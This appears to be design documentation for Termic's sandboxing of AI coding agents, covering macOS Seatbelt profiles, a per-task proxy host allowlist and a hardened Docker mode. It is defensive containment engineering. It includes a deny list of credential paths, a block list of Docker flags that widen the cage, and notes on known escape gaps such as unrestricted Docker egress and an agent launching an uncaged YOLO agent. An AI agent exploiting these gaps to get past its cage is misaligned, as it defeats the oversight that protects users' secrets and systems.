# Sandbox

Optional macOS [closed-lid permission](caffeinate.md) installs a sudoers rule
for the current uid and exactly `pmset disablesleep 0/1`. This grant is not
restricted to the signed Termic executable: unsandboxed agent processes under
that uid can use it too. It does not change the agent sandbox policy. The
popover provides permission removal after active changes have been restored.

`src-tauri/src/sandbox.rs` + `TaskSandboxDialog`. Per-task macOS sandbox-exec (Seatbelt) + per-task in-process HTTPS CONNECT proxy (`src-tauri/src/proxy.rs`).

## Off macOS (Windows, Linux)

Seatbelt is macOS-only, so there the only sandbox is Docker mode. A stored
Seatbelt mode (a Mac teammate's committed `.termic.yaml`, a project default,
`--sandbox enforce` from the CLI) reads as **Off** everywhere:
`Task::effective_sandbox_mode` in Rust and `effectiveSandboxMode` in
`src/lib/types.ts`, keyed off `sandbox::available()` and `SEATBELT_AVAILABLE`.
Before that, such a task reached `pty_spawn`, `provision` failed, and it
spawned uncaged while the frontend counted it caged and turned YOLO on. The
pickers show only Off and Docker there. Windows specifics of Docker mode:
[windows.md](windows.md).

## Scope

ONLY the agent CLI's PTY is sandboxed. AuxTerminal, setup script, run script, and archive script run unsandboxed by design — they're user-authored shell needing full reach. The carve-out is enforced by not passing `task_id` in `pty_spawn` / routing scripts through `run_script` which never calls `sandbox::provision`.

One scoped exception: a setup script follows `Project.setup_cage`, which
by default runs the setup of a task a caged agent created inside that
task's cage (see "Caged agents creating tasks" below). Run and archive
scripts, and setup for every task a person created, are unchanged.

## Modes (`SandboxMode`)

Four states, set per-task at create + editable later. `Enforce` is the full cage and is intentionally never weakened.

- **Off** — no cage.
- **Monitor** — allow everything, LOG every file op + network request.
- **Enforce** — full cage: seatbelt FS allow-list **and** network pinned to the loopback proxy.
- **EnforceFs** (serialized `"enforce-fs"`, UI "ENFORCING (FS)") — the **filesystem cage only**. Identical FS allow-list to `Enforce`, but the network sandbox is OFF: `render_profile` emits `(allow network*)` and `provision` starts **no proxy** (so `wrap_command` injects no `http_proxy`). For users who want write/read isolation but unrestricted egress (their own egress controls, VPN, non-HTTP traffic). UI consequence: every network surface is hidden in this mode (host allow-list field in both dialogs, "Blocked hosts" section + "+ domains" copy in the footer activity popover) — only FS rows show. YOLO auto-on (the FS seatbelt is still the real boundary), accent-colored shield.

## Layered model

1. `sandbox-exec -f <profile.sb>` — kernel seatbelt. Profile rendered to `$TMPDIR/termic-sandbox-<wsId>.sb`. A pure allow-list under `(deny default)`: reads and writes only where the profile carves them out (task + agent dirs, caches, system roots, runtime paths). Secrets (`~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.netrc`, `~/.docker/config.json`, `~/.kube`, `~/.config/gh/hosts.yml`) are denied by never being on that list, so an entry that covers one (`$HOME`, say) re-exposes it. The Keychain IS on the list (`~/Library/Keychains`, and every `mach-lookup` is allowed) unless the task blocks it: see "Keychain" below. `(deny network*)` except loopback to the proxy — UNLESS `EnforceFs`, which emits `(allow network*)` instead.
   **Allowed sockets** (GH #508): Enforce allows a unix-socket `network-bind` only under the dirs on the live socket list (`sandbox_socket_paths`, layered like Allowed paths: `Settings.sandbox_default_socket_paths` + the task's pinned list + the project's personal list, then the agent's own `Agent.sandbox_socket_paths` folded in by `render_profile`, resolved through `extends`). `socket_bind_rules` emits one `(allow network-bind (local unix-socket (regex ...)))` per entry: a plain entry becomes `^<dir>(/|$)` for both its `$HOME`/`$WORKSPACE`-substituted and canonical spellings (Seatbelt matches canonical paths, `/tmp` is `/private/tmp`), and a `regex:` entry passes through. Emitted ahead of the per-spawn and control-plane socket denies, which stay last. Bind alone is enough for go-plugin servers (OpenTofu/Terraform providers): the connect rides the existing outbound unix-socket allow, and no `network-inbound` allow is needed (removing one made no difference to `tofu plan`). The socket file itself is still a file write, so the dir has to be writable too (an Allowed path, or `/private/tmp` / TMPDIR, which are always writable). There is deliberately **no `.termic.yaml` layer**: a committed repo file must not open a bind for whoever clones it. Members of a multi-repo project carry no list either (a bind dir belongs to a tool, not a repo). The lists are local in config sync, like `sandbox_rw_paths`. A caged agent's `termic new` counts a wider socket list as looser (`cli_policy::wider_lists`, Enforce callers only, as for hosts). Empty everywhere = Enforce exactly as before. Pinned by `caged_agent_binds_unix_sockets_only_under_its_allowed_socket_dirs` (a real cage, `nc -lU`) and `socket_entries_render_as_anchored_bind_rules_in_enforce_only`.
2. Per-task **in-process CONNECT proxy** on an OS-assigned port (Rust thread inside Tauri binary). Regex hostname allowlist per CLI: claude→anthropic, gemini→google, codex→openai, muse→meta (`api.meta.ai` for both the Model API and the release channel, `auth.meta.com` + `accountscenter.meta.com` for the device-code login, `lookaside.facebook.com` for the launcher's binary download, so a blocked self-update reads as a stale version), devin→devin.ai + codeium (`api.devin.ai` for the API, `cli.devin.ai` for installs/updates, `app.devin.ai` for the web UI, plus the Codeium-lineage telemetry hosts the binary still dials: `server.codeium.com`, `unleash.codeium.com`, `*.sentry.io`, `openrouter.ai`) + baseline (github, gitlab, azure devops + its Entra token endpoint + the ARM host `az login` finishes through, npmjs, pypi, crates.io, CA OCSP) + task extras. Non-matching → HTTP 403. Stopped via `SandboxBundle::Drop` on PTY teardown. **Not started in `EnforceFs`** (no network sandbox).

## Key behaviors

- **Pinning**: `Task.sandbox_enabled` captured at create time. Edit later via `task_set_sandbox`, which persists AND SIGKILLs every live PTY (otherwise the running process holds the old profile). `TaskSandboxDialog` warns before save.
- **YOLO interaction**: spawn passes `yolo_args` when `isTaskCaged(task) || task.yolo` (`TerminalPane.tsx`), so a caged task (Enforce, EnforceFs, Docker) always gets them and the seatbelt is the real boundary. `Task.yolo` is per task (the global toolbar toggle was removed in 76953ad); the sidebar row shows a red `Zap` for YOLO without a cage. **Default for new tasks**: Settings → Sandbox "Start new tasks in YOLO" (`prefs.defaultYolo`), overridable per project (`Project.default_yolo`, personal only, never `.termic.yaml`). It only SEEDS `Task.yolo` at create, through `projectYoloDefault` + `yoloForCreate` (`src/lib/projectSandboxDefault.ts`): the New Task dialog shows it as a checkbox before Create (unticked, with the reason, when the first message came from a deep link or an issue, since someone else wrote it), the Race dialog seeds its own, and the sidebar + menu applies it with a `quick-create-yolo-note` saying so. It never reaches the CLI or MCP: `termic new` still needs an explicit `--yolo`, because an agent asking to run `termic new x` would otherwise spawn an agent that approves everything behind an approval prompt that looks harmless (see "Settled" below). For codex and muse the flag also turns off the agent's OWN sandbox, not just its prompts.
- **Muse Code brings its own seatbelt, and the two never nest.** Muse wraps its shell tool with `/usr/bin/sandbox-exec` itself (confirmed in the 1.0.2 binary: `macos_seatbelt`, `command wrapped with fixed macOS sandbox-exec path`) and turns it on by default, alongside its own tool-approval prompt. That would be a sandbox inside a sandbox except for the YOLO rule above: `isTaskCaged(task) || task.yolo` means a caged muse task ALWAYS gets `--yolo`, whose own description is "disable approval and sandboxing and trust this workspace for this run". So a caged task runs muse's cage off and termic's on, and an uncaged task runs muse's own, unnested. Neither combination stacks two profiles. If a future muse build stops accepting `--yolo`, this is the assumption that breaks, and the symptom would be muse's shell tool failing rather than anything termic reports.
- **Scheduled runs inherit their parent's cage** (GH #300): a run is created with the parent task's Seatbelt mode and allow-lists, explicitly, through `runSpecFromParent` (docs/data-model.md, "Recurring schedules"); nothing else inherits a sandbox. A run writes its report into `<project>/.termic/schedules/<slug>/`, inside the main checkout that is the run's task dir, so the write is allowed in every Seatbelt mode. Docker is refused: a schedule cannot be created on a Docker task, and a parent switched to Docker afterwards gets a failed slot, never a run on the host.
- **Default sets** baked into Rust (`builtin_rw_paths`/`builtin_deny_paths`, per-CLI `render_filter` in `sandbox.rs`). Project `sandbox_*` fields are extras only, seeded at task creation.
- **The config sync clone is inside the deny.** `<global_dir>/sync/` (config_sync.rs) holds the user's whole setup and a remote they can push to, so it lives under the data dir the final Seatbelt rule denies, and Docker mounts only named subfolders (`docker-agents/`, `docker-forge/`, `docker-gitfiles/`), never the data dir or `sync/`. Pinned by `config_sync::tests::the_clone_is_under_the_sandbox_deny` and `docker::tests::no_mount_reaches_the_config_sync_clone`. Anything that later mounts the data dir into a container has to keep `sync/` out. A user's extra mount cannot either: one whose host side resolves (symlinks followed, through a parent when the leaf does not exist yet) to the data dir or anything inside it is refused at save and skipped by `build_spec` (see "Per-task extra mounts" below). The sync's own git runs on the host, outside both cages, like every other git the app runs.
- **Recent denies**: `task_recent_denials(id, minutes?)` shells to `log show` filtered to task path + "deny". Surfaced in sandbox dialog under lazy `<details>`.
- **Live deny / access counters**: ONE app-wide `log stream` (`watch_task` in `sandbox.rs`) feeds the per-task trackers behind the deny popover and Monitor's activity view, however many sandboxed PTYs are open. Its predicate ORs the enforce clause (`Sandbox:` + `deny`) with the monitor clause (` allow ` + `file-`), and is system-wide, so every line is routed to a task by walking the pid's PPID chain (libproc, cached) up to a root `pty_spawn` registered with `register_root_pid`. Each `SandboxBundle` holds a `PathWatcher` handle, counted per task AND per mode, so a task left with a caged and a monitored agent (`task_set_sandbox` without restart) records both. The last one dropped kills the stream; a stream that dies on its own while handles remain is restarted, unless it died within 10s of starting. It used to be one stream per PTY with a `ps` per ancestry hop, see [performance.md](performance.md) bear trap 13. Known gap: the counters undercount. Of 60 denied writes fired 15s apart from one pane (each process alive 20s, ancestry verified), 3 were recorded. A raw `log stream` captured alongside saw only some of them and printed "Messages dropped during live streaming" dozens of times a minute, so live streaming sheds lines before termic sees them. Separately, a deny from a process that exited before its line was read can't be attributed: the ancestry walk needs the process alive.

## Docker sandbox (alternate mode, experimental)

`src-tauri/src/docker.rs` + Settings → Docker Sandbox (`DockerSection.tsx`) + `SandboxPicker.tsx` (`NewTaskDialog.tsx`, `TaskSandboxDialog.tsx`, and Settings → Sandbox, see "Unified picker" below). A mutually-exclusive alternative to Seatbelt: the agent CLI runs inside `docker run` instead, and can only touch what termic bind-mounts. See `docs/docker-sandbox/` for the full design + research.

- **Unified picker**: `SandboxPicker.tsx` renders FIVE peer options - Off, Seatbelt's Enforcing (FS) / Monitoring / Enforcing, and Docker Container (its own full-width row, since it's a different cage MECHANISM, not another intensity level of Seatbelt's) - as cards, or as one segmented strip with the picked mode's description under it (`layout="row"`, New Task's Isolation pane). Shared by `NewTaskDialog` (task creation, the strip), `TaskSandboxDialog` (editing an existing task), and Settings → Sandbox (the app-wide default, see below). This replaced an earlier two-tier design (an engine row, then a conditional Seatbelt submode grid underneath) once real usage showed Docker being reachable only from a second-level control read as an afterthought rather than a peer choice. `SandboxSelection` (`lib/types.ts`: `SandboxMode | "docker"`) is the flat type; `selectionFor(mode, dockerEnabled)` / `selectionToFields(selection)` convert to/from the SAME two independent backend fields (`sandbox_mode`, `docker_sandbox_enabled`) - still no new data model, just one picker instead of two, and `Docker` never gets a `monitor` submode of its own (there's nothing at the container level equivalent to Seatbelt's proxy/FS-op watcher to log). In `TaskSandboxDialog` the two engines keep their pre-existing, independent commit paths: Docker still commits IMMEDIATELY through its own confirm (`toggleDocker`/`task_set_docker`, always SIGKILLs), while Seatbelt stays a draft the Save button commits (`taskSetSandbox`/`task_set_sandbox`, restart-or-not choice) - `choose()` just decides which of the two a click should drive, rather than merging them into one commit; a Seatbelt card click there IS the final mode now (no separate submode step). Picking "Docker Container" always shows the `<u>network is unrestricted for now</u>` note (`DockerEngineNote`, same copy as Settings → Docker Sandbox) and, in the edit dialog, the "Preview command" toggle. Every confirm that CROSSES the Docker boundary (`toggleDocker` in either direction, `leaveDockerFor`) also carries `SESSION_LOSS_NOTE`: an agent keeps its history inside the cage it ran in (`docker-agents/<agent>` in Docker mode, the real `~/.claude` outside it), so the tab's stored session id names a conversation only one of the two stores has heard of, the post-switch `--resume` finds nothing, and `TerminalPane`'s `failedResume` path relaunches fresh. Nothing is deleted and nothing carries over, and the confirm is the last moment anyone can be told. A Seatbelt-to-Seatbelt mode change does NOT carry it, because that keeps the same store.
- **App-wide default**: Settings → Sandbox's "Sandbox new tasks by default" is the SAME `SandboxPicker`, backed by `usePrefs().globalDefaultSandboxKind` (a `SandboxSelection`, localStorage-only - never Rust-persisted). Used by `NewTaskDialog` as the last fallback when seeding a new task's selection: last-used habit (`newTaskLastSandboxMode`, now also tracks `"docker"`) → the project's own `default_sandbox_mode`/`default_sandbox` (still Seatbelt-only - a project can't default new tasks to Docker yet) → this app-wide pick. Migrated automatically from the old boolean `globalDefaultSandbox` pref the first time it's read (`true` → `"enforce"`, `false` → `"off"`) - the new key wins once it exists, so the migration runs at most once per browser profile.
- **Docker's own status icon**: `DockerSandboxIcon` (`SandboxIcon.tsx`, next to `SANDBOX_VISUALS`/`SandboxIcon`) is a `Container` glyph colored `DOCKER_SANDBOX_COLOR` (`var(--color-ok)`) - the same green Seatbelt's `enforce`/`enforce-fs` use, since Docker mode IS a real filesystem cage too, just via a different mechanism. (An earlier version used the warning red `--color-err` on the mistaken assumption it was already established for Seatbelt; that red is YOLO's "on but the cage isn't actually enforced" warning color and is unrelated to any sandbox mode's own identity.) Because Docker mode always stores `sandbox_mode` as `off` (mutually exclusive with Seatbelt), every surface that used to key off `effectiveSandboxMode(task) !== "off"` to decide whether to show a sandbox badge had to add an explicit `task.docker_sandbox_enabled` check FIRST - otherwise a Docker-sandboxed task showed no badge at all, reading as unsandboxed. Wired into the same four places `SandboxIcon` already appeared: the sidebar row badge + its task-menu item (`Sidebar.tsx`), the terminal footer chip (`TerminalPane.tsx`'s `FooterBar`), the top toolbar badge (`UnifiedBar.tsx`), and the command palette's "Sandbox settings" suffix (`CommandPalette.tsx`, text-only there - no icon to swap).
- **Sidebar row badge greys out when idle**: `SandboxIcon`/`DockerSandboxIcon` both take an `active` prop (default `true`, every other caller unaffected) - `false` forces the icon to the same faint gray as OFF regardless of mode, instead of its real color. Only the sidebar row's idle badge (`Sidebar.tsx`, `active={terminalTabs.length > 0}`) passes `false`; it used to show the mode's real color at reduced opacity whether or not the task had ever been launched, which read as "this task is actively caged" even for one sitting untouched. Fill (filled shield for `enforce`, outline for `enforce-fs`/`monitor`) still encodes the mode either way, so the two enforce modes stay distinguishable even gray. The YOLO-danger `Zap` badge in the same row is deliberately NOT included - it's a warning about a dangerous config, not a live status, so it stays red (just dimmer) even when idle.
- **YOLO auto-on covers Docker too**: `isTaskCaged(task)` (`lib/types.ts`) is `isSandboxEnforced(effectiveSandboxMode(task)) || task.docker_sandbox_enabled` - the single check every "is this task actually caged" call site now uses instead of the Seatbelt-only `isSandboxEnforced(effectiveSandboxMode(task))`. Needed because Docker mode always stores `sandbox_mode` as `off`, so the Seatbelt-only check alone can never see a Docker-sandboxed task as caged; before this fix, `--dangerously-skip-permissions` auto-on (`TerminalPane.tsx`'s spawn args and its live-toggle effect) and the sidebar's YOLO menu item (`Sidebar.tsx`) silently treated a Docker-caged task as uncaged. The drag-drop TMPDIR-staging workaround (`TerminalPane.tsx`, `sandboxed: () => isSandboxEnforced(...)`) deliberately still uses the Seatbelt-only check - it has no Docker equivalent.

- **Gating**: two switches AND together. `Settings.docker_sandbox_enabled` is the global master switch (Settings → Docker Sandbox); `Task.docker_sandbox_enabled` is the per-task pin, settable at CREATE time (`CreateTaskArgs`/`CreateMultiArgs`/`task_open_repo`/`task_import_worktree` all take it now) or later via `task_set_docker` (toggled from `TaskSandboxDialog`, mirrors `task_set_sandbox`'s SIGKILL-live-PTYs behavior, and rejects any `docker_extra_args` entry that could widen the cage: `--privileged`, `--cap-add`, `--network`/`--net`, `--pid`, `-v`/`--volume`/`--mount`, `--entrypoint`, `--user`, etc via `docker::validate_extra_args`). Mutually exclusive with Seatbelt at the DATA level, not just at spawn time: every creation path forces `sandbox_mode`/`sandbox_enabled` to off when `docker_sandbox_enabled` is true, so a task's stored fields never claim both cages are pinned on at once (`pty_spawn` also checks Docker FIRST as a second line of defense — when both happen to be on and an image is built, it skips the Seatbelt path entirely). If a task has `docker_sandbox_enabled` but the global switch is off, `pty_spawn` refuses the launch outright rather than silently falling through to an unsandboxed spawn, fail-closed.
- **Image**: one generic image for every agent, built from an editable Dockerfile (`docker_get_dockerfile` / `docker_set_dockerfile`, ships `src-tauri/assets/Dockerfile.default`). Content-addressed tag (`termic-sandbox:{hash}`) so an edit is detected as stale; build is a background action (`docker_build_image`, streams `docker-build://log` / `docker-build://done`) that never runs synchronously on the Rust spawn path (a multi-GB build would freeze the webview on that thread).
- **Rebuild nudge**: `Settings.docker_rebuild_frequency` (`off` / `daily` / `weekly`, default `daily`). Agents in the image are unpinned/always-latest (`Dockerfile.default`'s own header comment), so a cached rebuild is a no-op for freshness - a rebuild always runs `dockerBuildImage(true)` (`--no-cache --pull`, same as the manual "Update agents" button), never a cached build. `maybeRebuildDockerImageForLaunch` (`src/lib/dockerDailyRebuild.ts`) runs from the FRONTEND right before a Docker-mode task's agent spawns (`TerminalPane.tsx`, awaited before `ptySpawn`), and evaluates `isRebuildDue(frequency, lastBuiltDate)` against `docker::DockerImageStatus.last_built_date` (`docker.rs` records the local calendar date alongside the built tag; day-boundary math lives entirely in TS, unit-tested independent of IPC). Rather than silently rebuilding, it PROMPTS (`DockerRebuildPromptDialog`, resolved via `useUI().askDockerRebuild`) with "Rebuild now" / "Skip for now" and an inline frequency picker (`DockerRebuildFrequencyPicker`, shared with Settings → Docker Sandbox) so changing the cadence doesn't need a trip to Settings. "Skip for now" launches immediately on the existing image for someone in a hurry - it isn't sticky, so the next due launch prompts again. "Rebuild now" pushes an info toast, awaits the build, then a success/error toast; a failed rebuild toasts an error and still falls through to spawning with whatever image already exists rather than blocking the launch outright. Concurrent Docker-mode launches single-flight into one prompt/rebuild rather than opening two dialogs or racing two `docker build` calls for the same tag. Rebuilding the image is the ONLY thing that updates an agent CLI: every container runs with `--rm` (`render_argv`), so if an agent's own updater writes a new binary mid-session, that write lands in the container's throwaway layer, not the mounted per-agent config dir - the container is destroyed the moment its terminal closes and the next launch starts fresh from the image, silently reverting to whatever version was baked in at the last rebuild.
- **Mounts**: the worktree, its parent `.git` (worktree pointer resolution), composition members, and a persistent per-agent config dir under `<data_dir>/docker-agents/<agent_id>` (login + sessions + MCP config, shared across every Docker task of that agent, never the host's real `~/.claude` etc). NEVER mounts the whole container HOME (would shadow agent binaries baked in at build time).
- **Hardening**: every container runs with `--cap-drop ALL`, `--security-opt no-new-privileges:true`, and `--pids-limit 512` (rendered unconditionally in `render_argv`, before any task-supplied extra args).
- **Runs as the host user, not root**: `render_argv` adds `--user {host uid}:{host gid}` (`docker::host_uid_gid`, unix-only - `libc::getuid`/`getgid` on the HOST process, since it's the same user that already owns the worktree/agent-config-dir mounts, so ownership matches exactly with no chown needed; falls back to `0:0` on a non-unix build, where Docker mode isn't exercised yet). This exists because Claude Code refuses `--dangerously-skip-permissions` when the process is root - Docker-mode YOLO auto-on (see `isTaskCaged` above) was silently unusable for claude until this landed. `-u`/`--user` is in `UNSAFE_EXTRA_ARG_PREFIXES`, so a task can never override it via `docker_extra_args`. That host uid has no matching `/etc/passwd` entry inside the container, so `HOME=/root` and `USER=agent` are injected explicitly in `build_spec`'s env (every agent's config still lives under `/root`, unchanged - nothing moved to a uid-specific home) and `Dockerfile.default` makes everything baked in there usable by that uid at build time: the agent installs run under `umask 000` (its `SHELL` line, which also drops `~/.npm` per layer) and a final `find` chmods only what an installer locked down. Never a blanket `chmod -R /root`: overlayfs copies every file it touches into the new layer, which stored a second 2.7GB copy of every agent binary and ran smaller Docker disks out of space (#476).
- **Known gap: network is unrestricted**. Seatbelt tasks get a per-task CONNECT-proxy host allowlist (`sandbox_allowed_hosts`); Docker mode never reads that list and `render_argv` emits no `--network` flag, so every Docker-mode container gets the default bridge network with unrestricted outbound access. A compromised agent in Docker mode can reach any host; the equivalent Seatbelt-enforced task cannot. The filesystem cage is real, the network cage is not (yet).
- **Activity monitor**: the host pid tree `procmon.rs` walks cannot see into a container - the pid it finds is the `docker run` client, which sits nearly idle regardless of how busy the agent is, because the real work happens inside the daemon's VM. `PtySlot.docker_container` (the `--name` from `DockerSpec`) lets `procmon_roots` mark which rows are Docker-sandboxed; `docker::merge_stats` (in `docker.rs`, run inside `procmon_start`/`procmon_sample`'s `spawn_blocking`, never on the IPC thread) then overwrites those rows with a single batched `docker stats --no-stream` query covering every live Docker task, and keeps its own cpu_pct history per row since the host-based numbers the platform sampler already baked in are the wrong ones. `ProcRow.is_docker` badges the row in the UI and explains why its `children` breakdown is always empty (the container's real process tree isn't visible from the host either).
- **Cleanup**: `docker::cleanup_task` runs on task archive and on every `task_set_docker` call (turning Docker off OR staying on but editing `extra_args`/`extra_mounts`) - the latter closes a gap where `kill_task_ptys` only kills the local `docker run` client (attached foreground, no `-d`), never the container server-side, so the OLD container used to keep running until whatever tab this was happened to respawn on its own (which triggers `pty_spawn`'s own pre-spawn `cleanup_task`, belt-and-suspenders for exactly this). `docker::cleanup_all` runs on app quit AND on app startup (same reasoning: a crash or force-quit doesn't stop an attached container either, so a previous session's abandoned containers are reaped as soon as the next launch's `.setup()` runs, before anything in this session could plausibly own one).
- **Agent support**: `agent_config()` in `docker.rs` maps agent id → container config-dir wiring, deriving its mount paths from `agent_dirs::state_dirs()` (`src-tauri/src/agent_dirs.rs`) rather than its own hardcoded table - that module is the single source for "where does this agent's state live", shared with Seatbelt's default `sandbox_allowed_paths` (`default_agents()` in `lib.rs`) so the two don't hand-maintain separate copies that can drift. Docker's set is the CONFIRMED-state subset of what Seatbelt allows: Seatbelt additionally allows macOS-only extras (`Library/Application Support/*`, defensive XDG paths, claude's regex-covered sidecar files) that have no Docker-container equivalent and stay hand-authored in `default_agents()`. grok is deferred in Docker regardless of what `agent_dirs` lists for it (binary + skills + config all live under `~/.grok` with no clean relocation env, see `docs/docker-sandbox/findings.md`) — a grok login done inside a Docker task is lost on the next container run, since no persistent config dir is mounted for it. devin is deferred for the same shape of reason: its versioned CLI binaries live under `~/.local/share/devin` next to `credentials.toml`, so mounting that directory to keep the login would shadow the binary the image baked in.
- **gh / glab inside the container**: `Dockerfile.default` installs both CLIs (gh from its official apt repo; glab from the latest release `.deb`, resolved through the GitLab API and deliberately NON-FATAL so a JSON-shape change cannot fail the build and with it every Docker task), and bakes `credential.https://github.com.helper = !gh auth git-credential` (plus the gist and gitlab.com equivalents) into the image's `/root/.gitconfig` so `git push` over HTTPS works the moment `gh auth login` does. `gh auth setup-git` would write that same config into the container's throwaway layer and have to be re-run in every single container. The Azure DevOps CLI is deliberately NOT baked in (`az` is a heavyweight Python install; a user who wants it adds it to the Dockerfile's editable region), but `.azure` is already in the shared config dirs below, so an `az login` / `az devops login` run inside a container persists the same way. One hole worth knowing: `az` has no `auth git-credential` equivalent, so `az`-authenticated containers can run `az devops`/`az repos` but CANNOT `git push` to an HTTPS `dev.azure.com` remote - SSH remotes push fine. A related shadowing gotcha: `AZURE_CONFIG_DIR=/root/.azure` relocates `cliextensions/` under the mounted dir too, so an `azure-devops` extension baked at IMAGE BUILD time lands in `/root/.azure/cliextensions` and is then SHADOWED by the empty shared mount - install the extension at RUNTIME (`az extension add --name azure-devops` inside a container once; it writes into the shared dir and persists). A Dockerfile saved before this shipped has neither CLI, so Settings → Docker Sandbox flags it (keyed on the `cli.github.com` apt line) and points at "Reset to default". **How "customised" is decided changed, because the obvious way is wrong.** It used to be `saved == DEFAULT_DOCKERFILE`, which answers a different question: the moment termic ships a new default (adding an agent to it), every untouched Dockerfile reports as the user's own work and the only remedy offered is "Reset to default" - the one button someone who genuinely customised theirs must not press. Provenance is stored instead, in `Dockerfile.origin` beside the file: the generation and the shipped default it was written FROM. A saved Dockerfile still equal to its recorded origin was never edited, whatever today's default says, so `read_dockerfile` upgrades it in place and a customised one is left alone. `DOCKERFILE_GENERATION` is the blunt instrument for a release where an old file cannot be left behind at all (a broken base image, a security fix): bumping it sweeps EVERY saved Dockerfile back to the shipped default, edits included. Generation 1 is the introduction of the mechanism, since a profile predating it has no way to tell an edit from an older termic's write.
- **Your git identity**: the container has no `~/.gitconfig` of yours, so before this a commit made inside one failed with "Author identity unknown. *** Please tell me who you are." and had to be answered with `git config` again, in every container, forever. `build_spec` step 4d reads the identity the host would use *for that worktree* (`git -C <task path> config --get user.name` / `user.email`, repo-scoped so git resolves the whole chain, including an `[includeIf "gitdir:~/work/"]` block that a read of `~/.gitconfig` alone would miss), writes the two keys to `<data>/docker/gitconfig/<task id>` (one file per task, because two tasks can legitimately resolve different identities; temp + rename, so a container starting for one tab cannot read the file another tab's spawn is writing), and bind-mounts it READ-ONLY at git's XDG global config path. Nothing is mounted when the host has no identity.

  Two placements were rejected, and both are worth knowing because each is the obvious thing to try. Mounting the host's `~/.gitconfig` at `/root/.gitconfig` **shadows the image's own**, taking out `safe.directory = *` (without which git refuses every command in the bind-mounted worktree as "dubious ownership") and the gh/glab credential helpers in one go, and it drags `commit.gpgsign` and `credential.helper = osxkeychain` into a container that has neither. Injecting `GIT_AUTHOR_*` / `GIT_COMMITTER_*` env is less code and silently WRONG: env outranks repo-local config, so it rewrites the identity of every repo that deliberately sets its own. The XDG file is read at the GLOBAL level, which is below the repo's `.git/config` (mounted, step 2) and below the image's `~/.gitconfig` for any key that file sets, and it sets no `user.*`. Verified in the real image: with a repo-local `user.email`, the commit is attributed to the repo's, and without one, to the host's. One diagnostic trap, confirmed against the shipped image (git 2.39.5): `git config --list --global` does NOT list this file, only `~/.gitconfig`, despite `--global` being documented as reading both for read operations. Someone checking that way sees the image's four baked entries and concludes the identity never arrived. `git config --list --show-origin | grep user\.` and `git config --show-origin --get user.email` both show it, and name the file the value came from. Two visibility rules go with it, because a mount nobody can see is a mount nobody can audit. The read falls back to the HOME dir when the task path is not a directory, which is what makes the line appear in the SETTINGS-level command preview at all: that panel builds from `sample_preview_task()`, whose path is a deliberate placeholder, and it promises the reader that everything but the worktree path is what a real launch uses. And when no identity resolves from either place, `spec.warnings` gets the "No git identity found on this Mac" line, so the one case this feature cannot rescue says so in the preview instead of surfacing later as the agent's first commit failing. The XDG root follows a per-agent `XDG_CONFIG_HOME` when an agent sets one (git looks wherever that points, so a file at the default path would never be read), and the resulting target still goes through `persist_target_allowed`, so an `XDG_CONFIG_HOME` of `/etc` mounts nothing.

- **Shared config dirs**: `Settings.docker_shared_config_dirs` (Settings → Docker Sandbox → "Persisted directories & environment" → the **All agents** row at the top of the same list, seeded by `docker::default_shared_config_dirs` with `.config/gh` + `.config/glab-cli` + `.azure`). It lives IN that list rather than in a section of its own: "shared config dirs" and "persisted directories" were two names for one mechanism differing only in axis, and a reader had to work that out. Same chip UI (`DirChips`, shared with the per-agent rows so the two cannot drift into looking like different features), same patch-on-change save, no environment column because env is per agent by definition.

  The list itself is container dirs mounted into EVERY container, for every agent, from one host dir each under `docker::forge_config_host_dir()` (`<data>/docker-forge/`, host layout mirroring the container path). `build_spec` step 4b runs each entry through the same `sanitize_extra_dir` the per-agent list uses, and sets a config-dir env var when it recognises the CLI (`GH_CONFIG_DIR` / `GLAB_CONFIG_DIR` / `AZURE_CONFIG_DIR`, keyed on the entry's BASENAME so moving gh's dir still points the var at wherever it landed). This is the opposite axis to the per-agent rows beneath it: what goes here belongs to the USER, not to an agent vendor. A GitHub token is the same token whichever agent pushes with it, and a per-agent copy would mean logging in once per agent AND once per clone of one. The dirs start EMPTY, so nothing crosses from the Mac until someone runs `gh auth login` inside a container; both CLIs fall back to a plaintext token file when no keyring is reachable, which is the case in the image, so that login is what survives `--rm`. A user who lists `.config/gh` in an agent's own extra dirs keeps the per-agent mount instead: the explicit choice outranks the shared default, and the env var still names the same container path.

  **Not a mount of `/root/.config`.** Nesting would work (Docker orders mounts by destination depth, so a per-agent `.config/opencode` still applies underneath a blanket mount, verified), but an empty dir over the whole tree SHADOWS what the image put there at build time (`/root/.config/fish/completions/grok.fish` today, whatever an unpinned installer drops there next) — the exact failure `agent_dirs.rs` documents for grok — and it would pool every credential any agent ever created into one directory every other agent reads. One named dir at a time, each a deliberate choice.

  The host's real `~/.config/gh` is never mounted, for three independent reasons: on macOS gh keeps the token in the Keychain (`hosts.yml` holds no `oauth_token` at all), so the mount would hand the container an unauthenticated gh; a container-side `gh auth logout` would take out the login `forge.rs` runs termic's own PR panel on; and Seatbelt hard-denies that same file, so mounting it here would make the container the looser of the two cages.
- **Dropped and pasted files**: `build_spec` step 4c mounts `crate::attachments_dir()` (`$TMPDIR/termic-attachments`) READ-ONLY at the IDENTICAL absolute path, same convention as the worktree. Two gestures share it. A file DROPPED on a terminal lives somewhere no cage can read (Seatbelt hard-denies ~/Desktop and friends; a container simply has no such path), so `terminal_stage_file` copies it in and the staged path is what gets typed - `TerminalPane` now gates that on `isTaskCaged`, not `isSandboxEnforced`, because a Docker task used to get the raw path inserted and every read of it failed. An image PASTED into a terminal cannot reach the agent as text at all: xterm.js sends only bytes it was given down the PTY, and the agent inside the container is a Linux process whose own clipboard reader shells out to xclip / wl-paste with no route to the Mac's pasteboard, so ⌘V with a screenshot silently did nothing. So `clipboard_image_save` writes the bytes there and `TerminalPane`'s capture-phase `paste` listener sends that path instead, escaped by the same `shellEscapePath` a drop uses. See [ipc.md](ipc.md).

